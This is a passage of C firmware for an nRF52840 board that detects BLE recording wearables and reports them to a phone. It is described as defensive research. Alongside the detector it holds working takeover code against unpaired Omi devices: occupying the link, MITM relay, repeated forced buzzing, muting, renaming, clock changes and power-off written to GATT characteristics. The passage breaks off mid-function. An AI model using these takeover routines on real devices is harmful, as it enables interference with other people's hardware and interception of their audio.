/*
 * bugged-out-sentry: an "am I being bugged?" BLE detector and reporter (XIAO nRF52840).
 *
 * OBSERVER: scans every advertisement and matches it against a table of known
 *   recording-wearable signatures (128-bit service UUIDs, 16-bit service UUIDs,
 *   and advertised name prefixes). Each hit is recorded (address, name, RSSI,
 *   matched device, first/last seen, count) and logged over USB-CDC.
 *
 * PERIPHERAL: advertises a "Sentry" GATT service so a phone or a Web Bluetooth
 *   page can connect, receive a live notification per detection (compact JSON),
 *   and write a command characteristic to act on a target.
 *
 * CENTRAL: on command it occupies a DETECTED target (commands are rejected for any
 *   address not in the detection table) and, once held, does on-air what the phone
 *   app can: buzz, mute, LED, mic gain, clock, rename, and read the device's settings
 *   back, all discovered by characteristic UUID so it adapts across firmware. Full
 *   generic occupy/mirror/relay (MITM) is folded in from bugged-out-mitm.
 *
 * The signature table below is regenerated from takeover-poc/sentry/signatures.json.
 *
 * Authorised defensive research. Buzz, when latched, is a discrete haptic pulse every
 * ~1.2s (never a continuous drive).
 */
#include <zephyr/kernel.h>
#include <zephyr/device.h>
#include <string.h>
#include <stdio.h>
#include <zephyr/drivers/gpio.h>
#include <zephyr/drivers/uart.h>
#include <zephyr/drivers/adc.h>
#include <stdlib.h>
#include <hal/nrf_power.h>
#include "display.h"
#include <zephyr/sys/reboot.h>
#include <zephyr/sys/byteorder.h>
#include <zephyr/bluetooth/bluetooth.h>
#include <zephyr/bluetooth/conn.h>
#include <zephyr/bluetooth/uuid.h>
#include <zephyr/bluetooth/gatt.h>
#include <zephyr/bluetooth/att.h>
#include <zephyr/logging/log.h>
#include <hal/nrf_power.h>

LOG_MODULE_REGISTER(bugged_out_sentry, LOG_LEVEL_INF);

/* ===================================================================== */
/* Signature table: what a recording wearable looks like on the air.      */
/* ===================================================================== */
enum sig_kind { SIG_UUID128, SIG_UUID16, SIG_MFG, SIG_NAME_PREFIX };
/* MITM scope: open(in) / bonded-or-encrypted(out) / detectable-but-audio-not-on-BLE / unknown */
enum scope { SC_IN, SC_OUT, SC_NOTBLE, SC_UNKNOWN };

struct signature {
	const char *device;        /* human label */
	enum sig_kind kind;
	uint8_t  uuid128[16];      /* little-endian, as it appears on air (SIG_UUID128) */
	uint16_t uuid16;           /* SIG_UUID16 */
	uint16_t mfg_id;           /* SIG_MFG: Bluetooth SIG company id */
	const char *name_prefix;   /* SIG_NAME_PREFIX, case-insensitive */
	enum scope scope;
};

/* The table is GENERATED from sentry/signatures.json by sentry/gen_signatures.py,
 * so the researched catalogue is the single source of truth. Regenerate after
 * editing the JSON; do not hand-edit the rows. */
#include "signatures_gen.h"

static const char *scope_str(enum scope s)
{
	switch (s) {
	case SC_IN:     return "in-scope (open, tappable)";
	case SC_OUT:    return "bonded/encrypted (detect-only)";
	case SC_NOTBLE: return "audio not on BLE (detect-only)";
	default:        return "unknown";
	}
}

/* ===================================================================== */
/* LED                                                                    */
/* ===================================================================== */
static const struct gpio_dt_spec led_r = GPIO_DT_SPEC_GET(DT_ALIAS(led0), gpios);
static const struct gpio_dt_spec led_g = GPIO_DT_SPEC_GET(DT_ALIAS(led1), gpios);
static const struct gpio_dt_spec led_b = GPIO_DT_SPEC_GET(DT_ALIAS(led2), gpios);
static void led_set(bool r, bool g, bool b)
{ gpio_pin_set_dt(&led_r, r); gpio_pin_set_dt(&led_g, g); gpio_pin_set_dt(&led_b, b); }

/* ===================================================================== */
/* Detection table: dedupe + track seen recorders                         */
/* ===================================================================== */
#define MAX_SEEN 32
struct seen_dev {
	bt_addr_le_t addr;
	char  name[24];
	const char *device;     /* matched signature label */
	enum scope scope;
	int8_t rssi;
	uint32_t count;
	int64_t first_ms, last_ms;
	bool used;
};
static struct seen_dev seen[MAX_SEEN];
static int n_seen;
static uint32_t total_hits;
static uint32_t last_detect_ms;   /* uptime of the most recent detection, for the status screen */

/* Wall clock. The board has no RTC, only a monotonic uptime (k_uptime_get, ms
 * since boot). The browser writes the current UTC epoch on connect (cmd 0x06);
 * we keep the offset so every detection, including ones already logged before
 * the clock was set, gets a real timestamp (uptime is monotonic, so an earlier
 * first_ms maps back to a real wall time once the offset is known). Without this
 * the detection log is only relative and useless for correlating when/where a
 * recording device was encountered. */
static int64_t clock_offset_ms;   /* wall_ms = k_uptime_get() + clock_offset_ms */
static bool clock_set;
static uint32_t ms_to_epoch(int64_t uptime_ms)
{
	if (!clock_set) return 0;
	int64_t w = uptime_ms + clock_offset_ms;
	return w > 0 ? (uint32_t)(w / 1000) : 0;
}
static uint32_t now_epoch(void) { return ms_to_epoch(k_uptime_get()); }

static struct bt_conn *phone_conn;   /* the browser/phone on our Sentry service */
static struct bt_conn *tgt_conn;     /* our occupy link to a detected target */
static bt_addr_le_t tgt_addr;
static char target_name[32];         /* the target's advertised name, for the MITM clone */

/* forward */
static void sentry_notify_detection(struct seen_dev *d, bool is_new);

static struct seen_dev *find_seen(const bt_addr_le_t *a)
{
	for (int i = 0; i < n_seen; i++)
		if (seen[i].used && !bt_addr_le_cmp(&seen[i].addr, a)) return &seen[i];
	return NULL;
}

/* ===================================================================== */
/* Advert parsing + matching                                              */
/* ===================================================================== */
struct scan_ctx {
	const struct signature *match;
	char name[24];
	bool have_name;
};

static bool strncasematch(const char *s, const char *prefix)
{
	size_t n = strlen(prefix);
	for (size_t i = 0; i < n; i++) {
		char a = s[i], b = prefix[i];
		if (a >= 'A' && a <= 'Z') a += 32;
		if (b >= 'A' && b <= 'Z') b += 32;
		if (a != b || a == '\0') return false;
	}
	return true;
}

static bool adv_parse(struct bt_data *data, void *user_data)
{
	struct scan_ctx *c = user_data;

	if (data->type == BT_DATA_NAME_COMPLETE || data->type == BT_DATA_NAME_SHORTENED) {
		size_t n = MIN(data->data_len, sizeof(c->name) - 1);
		memcpy(c->name, data->data, n); c->name[n] = '\0'; c->have_name = true;
	} else if (data->type == BT_DATA_UUID128_ALL || data->type == BT_DATA_UUID128_SOME) {
		for (int off = 0; off + 16 <= data->data_len && !c->match; off += 16)
			for (int s = 0; s < N_SIGS; s++)
				if (SIGS[s].kind == SIG_UUID128 &&
				    !memcmp(data->data + off, SIGS[s].uuid128, 16)) { c->match = &SIGS[s]; break; }
	} else if (data->type == BT_DATA_UUID16_ALL || data->type == BT_DATA_UUID16_SOME) {
		for (int off = 0; off + 2 <= data->data_len && !c->match; off += 2) {
			uint16_t v = sys_get_le16(data->data + off);
			for (int s = 0; s < N_SIGS; s++)
				if (SIGS[s].kind == SIG_UUID16 && SIGS[s].uuid16 == v) { c->match = &SIGS[s]; break; }
		}
	} else if (data->type == BT_DATA_MANUFACTURER_DATA && data->data_len >= 2 && !c->match) {
		uint16_t company = sys_get_le16(data->data);   /* first 2 bytes = SIG company id */
		for (int s = 0; s < N_SIGS; s++)
			if (SIGS[s].kind == SIG_MFG && SIGS[s].mfg_id == company) { c->match = &SIGS[s]; break; }
	}
	return true;   /* keep parsing all AD structures */
}

static void record_hit(const bt_addr_le_t *addr, int8_t rssi, struct scan_ctx *c)
{
	total_hits++;
	last_detect_ms = k_uptime_get();
	struct seen_dev *d = find_seen(addr);
	bool is_new = false;
	if (!d) {
		if (n_seen < MAX_SEEN) {
			d = &seen[n_seen++];
		} else {
			/* table full: evict the least-recently-seen entry so a flood of spoofed
			 * addresses cannot permanently blind the detector to new devices. */
			struct seen_dev *lru = &seen[0];
			for (int i = 1; i < MAX_SEEN; i++) if (seen[i].last_ms < lru->last_ms) lru = &seen[i];
			d = lru;
		}
		memset(d, 0, sizeof(*d));
		bt_addr_le_copy(&d->addr, addr);
		d->first_ms = k_uptime_get();
		d->used = true;
		is_new = true;
	}
	d->rssi = rssi;
	d->count++;
	d->last_ms = k_uptime_get();
	d->device = c->match->device;
	d->scope = c->match->scope;
	if (c->have_name) { strncpy(d->name, c->name, sizeof(d->name) - 1); d->name[sizeof(d->name) - 1] = '\0'; }

	if (is_new || (d->count % 100) == 0) {
		char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(addr, s, sizeof(s));
		LOG_WRN("%s RECORDING DEVICE: %s  addr=%s  name='%s'  rssi=%d  (%s)",
			is_new ? ">>> NEW" : "still here:", d->device, s, d->name, rssi, scope_str(d->scope));
		led_set(true, false, false);   /* red blip */
	}
	sentry_notify_detection(d, is_new);
}

static void scan_cb(const bt_addr_le_t *addr, int8_t rssi, uint8_t adv_type,
		    struct net_buf_simple *ad)
{
	struct scan_ctx c = {0};
	struct net_buf_simple copy = *ad;   /* bt_data_parse consumes the buf */
	bt_data_parse(ad, adv_parse, &c);
	if (!c.match && (adv_type == BT_GAP_ADV_TYPE_SCAN_RSP || !c.have_name)) {
		/* nothing yet; also re-check name-prefix sigs against any name we got */
	}
	if (!c.match && c.have_name) {
		for (int s = 0; s < N_SIGS; s++)
			if (SIGS[s].kind == SIG_NAME_PREFIX && strncasematch(c.name, SIGS[s].name_prefix))
				{ c.match = &SIGS[s]; break; }
	}
	ARG_UNUSED(copy);
	if (c.match) record_hit(addr, rssi, &c);
}

/* ===================================================================== */
/* Sentry GATT service (phone / Web Bluetooth)                            */
/* ===================================================================== */
/* b0dd1e55 = "boddless/bugged"; svc + detections(notify) + command(write) + status(notify). */
#define SENTRY_SVC_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0001,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_DET_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0002,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_CMD_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0003,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_STA_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0004,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_INFO_VAL BT_UUID_128_ENCODE(0xb0dd1e55,0x0005,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
static struct bt_uuid_128 sentry_svc = BT_UUID_INIT_128(SENTRY_SVC_VAL);
static struct bt_uuid_128 sentry_det = BT_UUID_INIT_128(SENTRY_DET_VAL);
static struct bt_uuid_128 sentry_cmd = BT_UUID_INIT_128(SENTRY_CMD_VAL);
static struct bt_uuid_128 sentry_sta = BT_UUID_INIT_128(SENTRY_STA_VAL);
static struct bt_uuid_128 sentry_info = BT_UUID_INIT_128(SENTRY_INFO_VAL);   /* read-back of held-device settings */
static bool sta_subscribed, info_subscribed;
static void sta_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ sta_subscribed = (value == BT_GATT_CCC_NOTIFY); }
static void info_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ info_subscribed = (value == BT_GATT_CCC_NOTIFY); }
static void sentry_notify_status(void);

static bool det_subscribed;
static void det_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ det_subscribed = (value == BT_GATT_CCC_NOTIFY); }

/* Browser-driven modes against a detected target. */
enum tgt_action { ACT_NONE, ACT_BUZZ, ACT_HOLD, ACT_MITM, ACT_CTRL };
static enum tgt_action tgt_act;
static void cmd_target(const bt_addr_le_t *addr, enum tgt_action act);
static void cmd_release(void);
static void read_settings(void);   /* read the held device's settings, report over INFO */

/* Shared command dispatch: [opcode][addr_type(1)][addr(6, little-endian)].
 * Driven by the BLE command characteristic AND by the USB console side-channel,
 * so the board stays controllable even when its BLE control link is gone. */
/* Filled by the 0x07 control-write command; consumed by the ACT_CTRL path below.
 * 32 bytes so a device rename (devName string) fits, not just 1-byte settings. */
static struct bt_uuid_128 ctrl_char_uuid;
static uint8_t ctrl_val[32];
static uint8_t ctrl_len;
/* Optional secondary characteristic to try if the primary is not found. Currently
 * always NULL: the browser picks the right characteristic per firmware from the
 * read-back, so no blind on-device fallback is needed. */
static const struct bt_uuid_128 *ctrl_fallback;
/* When true, a write runs over the CURRENTLY HELD link and does NOT release after;
 * this is how buzz / control writes work once you have taken a device over. */
static bool hold_write;
static void held_write_do(enum tgt_action which);
static bool holding_same(const bt_addr_le_t *t)
{
	return tgt_conn && tgt_act == ACT_HOLD && t->type == tgt_addr.type &&
	       !memcmp(t->a.val, tgt_addr.a.val, 6);
}
/* Latching buzz: while on, pulse the held device every ~1.2s (each pulse is a
 * discrete ~300ms haptic burst with a gap, never a continuous drive) until toggled
 * off, released, or disconnected, so it reads as a continuous buzz. */
static bool buzz_latch;
static void buzz_loop_handler(struct k_work *work);
static K_WORK_DELAYABLE_DEFINE(buzz_loop_work, buzz_loop_handler);
static void buzz_latch_stop(void) { buzz_latch = false; k_work_cancel_delayable(&buzz_loop_work); }

/* Only act on a target the board has actually detected. Rejects a bystander on the
 * open command channel from naming an arbitrary BLE address to attack. */
static bool target_allowed(const bt_addr_le_t *t)
{
	if (find_seen(t)) return true;
	LOG_WRN("command rejected: target not in the detection table");
	return false;
}

static void dispatch_cmd(const uint8_t *p, uint16_t len)
{
	if (len < 1) return;
	if (p[0] == 0x01 && len >= 8) {            /* buzz: [..][mode] 0=one pulse, 1=latch on, 2=latch off */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		uint8_t mode = (len >= 9) ? p[8] : 0;
		if (mode == 2) { LOG_INF("command: BUZZ latch off"); buzz_latch_stop(); }
		else if (holding_same(&t)) {
			if (mode == 1) { LOG_INF("command: BUZZ latch on (held)"); buzz_latch = true;
					 held_write_do(ACT_BUZZ); k_work_schedule(&buzz_loop_work, K_MSEC(1200)); }
			else { LOG_INF("command: BUZZ held target"); held_write_do(ACT_BUZZ); }
		} else if (target_allowed(&t)) { LOG_INF("command: BUZZ target"); cmd_target(&t, ACT_BUZZ); }
	} else if (p[0] == 0x03 && len >= 8) {     /* takeover: occupy and HOLD (off-air to others) */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		if (target_allowed(&t)) { LOG_INF("command: TAKEOVER (hold) target"); cmd_target(&t, ACT_HOLD); }
	} else if (p[0] == 0x05 && len >= 8) {     /* MITM: occupy + mirror + clone + relay */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		if (target_allowed(&t)) { LOG_INF("command: MITM target"); cmd_target(&t, ACT_MITM); }
	} else if (p[0] == 0x04) {                 /* release the held target, resume scanning */
		LOG_INF("command: RELEASE target");
		cmd_release();
	} else if (p[0] == 0x02) {
		LOG_INF("command: clear detection table");
		memset(seen, 0, sizeof(seen)); n_seen = 0;
	} else if (p[0] == 0x07 && len >= 10) {    /* control-write: [0x07][type][6 addr][sel][value...] */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		uint8_t sel = p[8];
		const uint8_t *val = &p[9]; uint16_t vlen = len - 9;
		uint32_t w0;   /* Omi char: settings service 19B1001x / time-sync 19B10031 */
		switch (sel) {
		case 0x11: w0 = 0x19B10011; break;   /* ledDim (LED on/off) */
		case 0x12: w0 = 0x19B10012; break;   /* micGain */
		case 0x14: w0 = 0x19B10014; break;   /* devName (rename; value is the name string) */
		case 0x15: w0 = 0x19B10015; break;   /* mute */
		case 0x16: w0 = 0x19B10016; break;   /* power (off) */
		case 0x31: w0 = 0x19B10031; break;   /* time-sync (set target clock) */
		default: LOG_WRN("control-write: unknown sel 0x%02x", sel); return;
		}
		struct bt_uuid_128 u = BT_UUID_INIT_128(
			BT_UUID_128_ENCODE(w0, 0xe8f2, 0x537e, 0x4f6c, 0xd104768a1214));
		ctrl_char_uuid = u;
		/* No blind fallback: the browser reads m15 and picks mute (0x15) vs mic-gain-0
		 * per firmware, so it never sends 0x15 to a legacy device. A 0x15->0x14 fallback
		 * could write a mute byte into a current device's NAME char on a transient
		 * discovery miss, so it is deliberately disabled. */
		ctrl_fallback = NULL;
		ctrl_len = MIN(vlen, (uint16_t)sizeof(ctrl_val));
		memcpy(ctrl_val, val, ctrl_len);
		LOG_INF("command: CONTROL-WRITE sel=0x%02x len=%u", sel, ctrl_len);
		if (holding_same(&t)) held_write_do(ACT_CTRL);          /* write over the held link, stay held */
		else if (target_allowed(&t)) cmd_target(&t, ACT_CTRL);   /* else occupy -> write -> release */
	} else if (p[0] == 0x08) {                 /* read the held device's settings, report over INFO */
		LOG_INF("command: READ SETTINGS");
		read_settings();
	} else if (p[0] == 0x06 && len >= 5) {     /* set board clock: [0x06][u32 LE epoch seconds] */
		uint32_t epoch = sys_get_le32(&p[1]);
		clock_offset_ms = (int64_t)epoch * 1000 - k_uptime_get();
		clock_set = true;
		LOG_WRN("command: SET CLOCK epoch=%u (detection log now wall-clock timestamped)", epoch);
		sentry_notify_status();
	}
}

/* All commands (BLE GATT write AND the USB console) are marshalled through this
 * queue and run on the system workqueue, so the USB thread and the BLE callback
 * context never mutate the GATT state machines concurrently. */
struct cmd_msg { uint8_t buf[20]; uint16_t len; };
K_MSGQ_DEFINE(cmd_msgq, sizeof(struct cmd_msg), 8, 4);
static void cmd_work_handler(struct k_work *w)
{
	ARG_UNUSED(w);
	struct cmd_msg m;
	while (k_msgq_get(&cmd_msgq, &m, K_NO_WAIT) == 0) dispatch_cmd(m.buf, m.len);
}
static K_WORK_DEFINE(cmd_work, cmd_work_handler);
static void queue_cmd(const uint8_t *p, uint16_t len)
{
	struct cmd_msg m; m.len = MIN(len, (uint16_t)sizeof(m.buf));
	memcpy(m.buf, p, m.len);
	if (k_msgq_put(&cmd_msgq, &m, K_NO_WAIT) == 0) k_work_submit(&cmd_work);
	else LOG_WRN("command queue full; dropped");
}

static ssize_t sentry_cmd_write(struct bt_conn *conn, const struct bt_gatt_attr *attr,
				const void *buf, uint16_t len, uint16_t offset, uint8_t flags)
{
	ARG_UNUSED(conn); ARG_UNUSED(attr); ARG_UNUSED(offset); ARG_UNUSED(flags);
	queue_cmd(buf, len);   /* run on the workqueue, serialised with USB + k_work handlers */
	return len;
}

BT_GATT_SERVICE_DEFINE(sentry_gatt,
	BT_GATT_PRIMARY_SERVICE(&sentry_svc),
	BT_GATT_CHARACTERISTIC(&sentry_det.uuid, BT_GATT_CHRC_NOTIFY, BT_GATT_PERM_NONE,
			       NULL, NULL, NULL),
	BT_GATT_CCC(det_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
	BT_GATT_CHARACTERISTIC(&sentry_cmd.uuid, BT_GATT_CHRC_WRITE | BT_GATT_CHRC_WRITE_WITHOUT_RESP,
			       BT_GATT_PERM_WRITE, NULL, sentry_cmd_write, NULL),
	BT_GATT_CHARACTERISTIC(&sentry_sta.uuid, BT_GATT_CHRC_NOTIFY, BT_GATT_PERM_NONE,
			       NULL, NULL, NULL),
	BT_GATT_CCC(sta_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
	/* INFO: read-back of the held device's settings (value attr = attrs[10]) */
	BT_GATT_CHARACTERISTIC(&sentry_info.uuid, BT_GATT_CHRC_NOTIFY, BT_GATT_PERM_NONE,
			       NULL, NULL, NULL),
	BT_GATT_CCC(info_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
);

/* compact JSON per detection; attrs[2] is the detections value attr */
static void sentry_notify_detection(struct seen_dev *d, bool is_new)
{
	if (!phone_conn || !det_subscribed) return;
	char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&d->addr, s, sizeof(s));
	char nm[sizeof(d->name)]; size_t ni = 0;   /* escape the advertised name: it is attacker-controlled */
	for (const char *p = d->name; *p && ni < sizeof(nm) - 1; p++)
		nm[ni++] = (*p < 32 || *p > 126 || *p == '"' || *p == '\\') ? '.' : *p;
	nm[ni] = '\0';
	char js[256];   /* device labels run to ~64 chars; keep JSON valid, never truncated */
	/* first/last are UTC epoch seconds once the clock is set, else 0 (unknown). */
	int n = snprintf(js, sizeof(js),
		"{\"new\":%d,\"dev\":\"%s\",\"addr\":\"%s\",\"name\":\"%s\",\"rssi\":%d,\"scope\":\"%s\",\"n\":%u,\"first\":%u,\"last\":%u}",
		is_new ? 1 : 0, d->device, s, nm, d->rssi, scope_str(d->scope), d->count,
		ms_to_epoch(d->first_ms), ms_to_epoch(d->last_ms));
	if (n <= 0) return;
	bt_gatt_notify(phone_conn, &sentry_gatt.attrs[2], js, MIN((size_t)n, sizeof(js) - 1));
}

/* status channel: the board's current mode/target, so the browser can show it.
 * attrs[7] is the status value attr (primary, det+ccc, cmd, status+ccc). */
static struct bt_conn *victim_conn;   /* fwd decl: a victim on our clone (defined with the MITM block) */
static uint32_t relay_fwd;             /* fwd decl: frames relayed to the victim */
static void sentry_notify_status(void)
{
	if (!phone_conn || !sta_subscribed) return;
	char s[BT_ADDR_LE_STR_LEN] = "-";
	if (tgt_conn) bt_addr_le_to_str(&tgt_addr, s, sizeof(s));
	const char *mode = !tgt_conn ? "scan" : tgt_act == ACT_BUZZ ? "buzz" :
			   tgt_act == ACT_MITM ? "mitm" : "held";
	char js[176];
	int n;
	if (tgt_act == ACT_MITM)   /* add MITM success: victim connected + frames relayed */
		n = snprintf(js, sizeof(js), "{\"mode\":\"%s\",\"target\":\"%s\",\"clock\":%u,\"buzz\":%d,\"victim\":%d,\"fwd\":%u}",
			     mode, s, now_epoch(), buzz_latch ? 1 : 0, victim_conn ? 1 : 0, relay_fwd);
	else
		n = snprintf(js, sizeof(js), "{\"mode\":\"%s\",\"target\":\"%s\",\"clock\":%u,\"buzz\":%d}",
			     mode, s, now_epoch(), buzz_latch ? 1 : 0);
	if (n > 0) bt_gatt_notify(phone_conn, &sentry_gatt.attrs[7], js, MIN((size_t)n, sizeof(js)));
}

/* ===================================================================== */
/* Command: occupy a target and fire ONE haptic pulse (Omi cab1ab96)      */
/* ===================================================================== */
#define OMI_HAPTIC_FALLBACK 0x0027   /* value handle if discovery fails */
static const struct bt_uuid_128 haptic_char_uuid =
	BT_UUID_INIT_128(BT_UUID_128_ENCODE(0xcab1ab96,0x2ea5,0x4f4d,0xbb56,0x874b72cfc984));
static uint16_t haptic_handle;
static struct bt_gatt_discover_params hdisc;
static struct bt_gatt_write_params hwrite;
static uint8_t buzz_val = 0x02;   /* ~300ms pulse */

static void buzz_done(struct bt_conn *conn, uint8_t err, struct bt_gatt_write_params *p)
{
	ARG_UNUSED(p);
	LOG_INF("buzz write: err=%u", err);
	if (hold_write) { hold_write = false; return; }   /* wrote over a held link: stay held */
	if (tgt_conn) bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
}

static void fire_buzz(struct bt_conn *conn, uint16_t handle)
{
	haptic_handle = handle;
	hwrite.func = buzz_done;
	hwrite.handle = handle;
	hwrite.offset = 0;
	hwrite.data = &buzz_val;
	hwrite.length = 1;
	int e = bt_gatt_write(conn, &hwrite);
	if (e) { LOG_WRN("buzz write start failed (%d); fallback handle", e); }
}

static uint8_t hdisc_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			struct bt_gatt_discover_params *params)
{
	if (!attr) {
		if (!haptic_handle) { LOG_WRN("haptic char not found; using fallback"); fire_buzz(conn, OMI_HAPTIC_FALLBACK); }
		return BT_GATT_ITER_STOP;
	}
	const struct bt_gatt_chrc *chrc = attr->user_data;
	fire_buzz(conn, chrc->value_handle);
	return BT_GATT_ITER_STOP;
}

/* Generic target control-write: occupy, discover a named characteristic, write a
 * value, release. The same occupy->write->release shape as buzz, but for any Omi
 * control characteristic (settings service 19B1001x, time-sync 19B10031). This is
 * how the browser demonstrates real device-control write abuse (flash LED, mute,
 * set the target's clock, power off) on an unpaired link. Only works while the
 * target is free, same as buzz. (ctrl_char_uuid/ctrl_val/ctrl_len are declared
 * above dispatch_cmd, which fills them from the 0x07 command.) */
static void ctrl_done(struct bt_conn *conn, uint8_t err, struct bt_gatt_write_params *p)
{
	ARG_UNUSED(conn); ARG_UNUSED(p);
	LOG_WRN("control write: err=%u", err);
	if (hold_write) { hold_write = false; return; }   /* wrote over a held link: stay held */
	if (tgt_conn) bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
}
static void fire_ctrl(struct bt_conn *conn, uint16_t handle)
{
	hwrite.func = ctrl_done; hwrite.handle = handle; hwrite.offset = 0;
	hwrite.data = ctrl_val; hwrite.length = ctrl_len;
	int e = bt_gatt_write(conn, &hwrite);
	if (e) { LOG_WRN("control write start failed (%d)", e);
		 if (tgt_conn) bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN); }
}
static uint8_t cdisc_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			struct bt_gatt_discover_params *params)
{
	ARG_UNUSED(params);
	if (!attr) {
		if (ctrl_fallback) {   /* primary char absent; try the firmware-variant fallback (mute 0x14) */
			LOG_WRN("control char not found; trying fallback UUID");
			ctrl_char_uuid = *ctrl_fallback; ctrl_fallback = NULL;
			hdisc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
			hdisc.start_handle = 0x0001; hdisc.end_handle = 0xffff;
			hdisc.uuid = &ctrl_char_uuid.uuid; hdisc.func = cdisc_cb;
			if (!bt_gatt_discover(conn, &hdisc)) return BT_GATT_ITER_STOP;
		}
		LOG_WRN("control char not found on this device");
		if (!hold_write && tgt_conn) bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
		hold_write = false;   /* char absent: stay held if we were, just no write */
		return BT_GATT_ITER_STOP;
	}
	const struct bt_gatt_chrc *chrc = attr->user_data;
	fire_ctrl(conn, chrc->value_handle);
	return BT_GATT_ITER_STOP;
}

/* Write over the ALREADY-HELD link (takeover in progress) and stay held: this is
 * how buzz / control writes work once a device is taken over. The link is settled,
 * so discover immediately. hold_write makes the write-done callbacks keep the link. */
static void held_write_do(enum tgt_action which)
{
	if (!tgt_conn) return;
	hold_write = true;
	hdisc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
	hdisc.start_handle = 0x0001; hdisc.end_handle = 0xffff;
	if (which == ACT_BUZZ) { haptic_handle = 0; hdisc.uuid = &haptic_char_uuid.uuid; hdisc.func = hdisc_cb; }
	else { hdisc.uuid = &ctrl_char_uuid.uuid; hdisc.func = cdisc_cb; }
	if (bt_gatt_discover(tgt_conn, &hdisc)) { LOG_WRN("held write: discover failed"); hold_write = false; }
}

/* Latching-buzz tick: pulse the held device, then reschedule in 5s. */
static void buzz_loop_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!buzz_latch || !tgt_conn || tgt_act != ACT_HOLD) { buzz_latch = false; return; }
	held_write_do(ACT_BUZZ);
	k_work_schedule(&buzz_loop_work, K_MSEC(1200));
}

/* ===================================================================== */
/* Read back the held device's settings and report them to the browser.   */
/* Read by UUID over the held link (no discovery, firmware-agnostic for    */
/* the Omi 19B1 family), then notify a compact JSON over the INFO char. So  */
/* the sentry can read current levels, not just write them.                */
/* ===================================================================== */
#define N_SET 7
static const struct bt_uuid_128 u_gain  = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10012,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid_128 u_dim   = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10011,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid_128 u_mute  = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10015,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid_128 u_chg   = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10013,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid_128 u_name  = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10014,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid_16  u_batt  = BT_UUID_INIT_16(0x2A19);
static const struct bt_uuid_128 u_codec = BT_UUID_INIT_128(BT_UUID_128_ENCODE(0x19B10002,0xe8f2,0x537e,0x4f6c,0xd104768a1214));
static const struct bt_uuid *set_uuids[N_SET] = { &u_gain.uuid, &u_dim.uuid, &u_mute.uuid, &u_chg.uuid, &u_name.uuid, &u_batt.uuid, &u_codec.uuid };
static uint8_t set_raw[N_SET][24];
static uint8_t set_rawlen[N_SET];
static int set_cursor;
static bool set_busy;   /* a read-by-UUID chain is in flight; reject a re-entrant 0x08 */
static struct bt_gatt_read_params set_rp;
static void set_read_next(struct bt_conn *conn);

static void sentry_notify_info(void)
{
	/* Firmware variants: current builds have mute at 0x15 and the device name at
	 * 0x14; pre-2026-09 builds have mute at 0x14 and no name char. m15 = 0x15 is
	 * present (current layout), so the browser only offers Rename then. */
	int m15 = set_rawlen[2] > 0;
	int mute = m15 ? set_raw[2][0] : (set_rawlen[4] ? set_raw[4][0] : -1);
	char nm[24] = {0};
	if (m15 && set_rawlen[4]) { uint8_t n = MIN(set_rawlen[4], (uint8_t)(sizeof(nm)-1)); memcpy(nm, set_raw[4], n); }
	for (char *p = nm; *p; p++) if (*p < 32 || *p > 126 || *p == '"' || *p == '\\') *p = '.';
	#define SV(i) (set_rawlen[i] ? set_raw[i][0] : -1)
	LOG_WRN("settings read: gain=%d dim=%d mute=%d(m15=%d) chg=%d batt=%d codec=%d name='%s'",
		SV(0), SV(1), mute, m15, SV(3), SV(5), SV(6), nm);
	if (!phone_conn || !info_subscribed) return;
	char js[220];
	int n = snprintf(js, sizeof(js),
		"{\"gain\":%d,\"dim\":%d,\"mute\":%d,\"m15\":%d,\"charging\":%d,\"batt\":%d,\"codec\":%d,\"name\":\"%s\"}",
		SV(0), SV(1), mute, m15, SV(3), SV(5), SV(6), nm);
	#undef SV
	if (n > 0) bt_gatt_notify(phone_conn, &sentry_gatt.attrs[10], js, MIN((size_t)n, sizeof(js) - 1));
}
static uint8_t set_read_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_read_params *params,
			   const void *data, uint16_t length)
{
